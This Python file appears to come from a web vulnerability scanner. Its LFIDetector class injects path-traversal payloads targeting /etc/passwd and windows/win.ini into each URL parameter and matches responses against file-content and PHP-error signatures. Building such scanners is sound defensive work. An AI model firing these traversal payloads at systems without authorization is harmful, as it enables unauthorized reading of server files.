import re
import urllib.parse
from typing import Dict, List, Any
from scanner.crawler import CrawledPage

class LFIDetector:
    """
    Detects Local File Inclusion (LFI) by injecting path traversal payloads into URL parameters.
    """

    PAYLOADS = [
        "../../../etc/passwd",
        "../../../../../../../../../../../../etc/passwd",
        "/etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd",
        "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
        "../../../../../../../../../../../../windows/win.ini",
    ]

    SIGNATURES = [
        (re.compile(r"root:x:0:0:root", re.IGNORECASE), "Linux /etc/passwd contents found"),
        (re.compile(r"\[extensions\]", re.IGNORECASE), "Windows win.ini contents found"),
        (re.compile(r"\[fonts\]", re.IGNORECASE), "Windows win.ini contents found"),
        (re.compile(r"Warning: include\(.*etc/passwd\)", re.IGNORECASE), "PHP include error leaking path"),
        (re.compile(r"failed to open stream: No such file or directory", re.IGNORECASE), "PHP file inclusion error"),
    ]

    def detect(self, page: CrawledPage) -> List[Dict[str, Any]]:
        vulnerabilities = []
        parsed = urllib.parse.urlparse(page.url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)

        if not params:
            return vulnerabilities

        import urllib.request
        import urllib.error

        for key, value in params:
            for payload in self.PAYLOADS:
                # Replace the current parameter with the payload
                new_params = [(k, payload if k == key else v) for k, v in params]
                new_query = urllib.parse.urlencode(new_params)
                test_url = urllib.parse.urlunparse(parsed._replace(query=new_query))

                # Inject the payload via HTTP GET request
                try:
                    req = urllib.request.Request(test_url, headers={"User-Agent": "AstraNet LFIDetector"})
                    with urllib.request.urlopen(req, timeout=5) as response:
                        html = response.read().decode("utf-8", errors="ignore")
                except urllib.error.HTTPError as e:
                    try:
                        html = e.read().decode("utf-8", errors="ignore")
                    except Exception:
                        html = ""
                except Exception:
                    continue

                # Check signatures
                for regex, description in self.SIGNATURES:
                    if regex.search(html):
                        vulnerabilities.append({
                            "type": "Local File Inclusion (LFI)",
                            "severity": "high",
                            "description": f"Potential LFI discovered. {description} when injecting payload.",
                            "url": test_url,
                            "param": key,
                            "evidence": payload,
                            "cvss_score": 7.5,
                        })
                        break # Found one vuln for this parameter + payload combination, move on

        return vulnerabilities
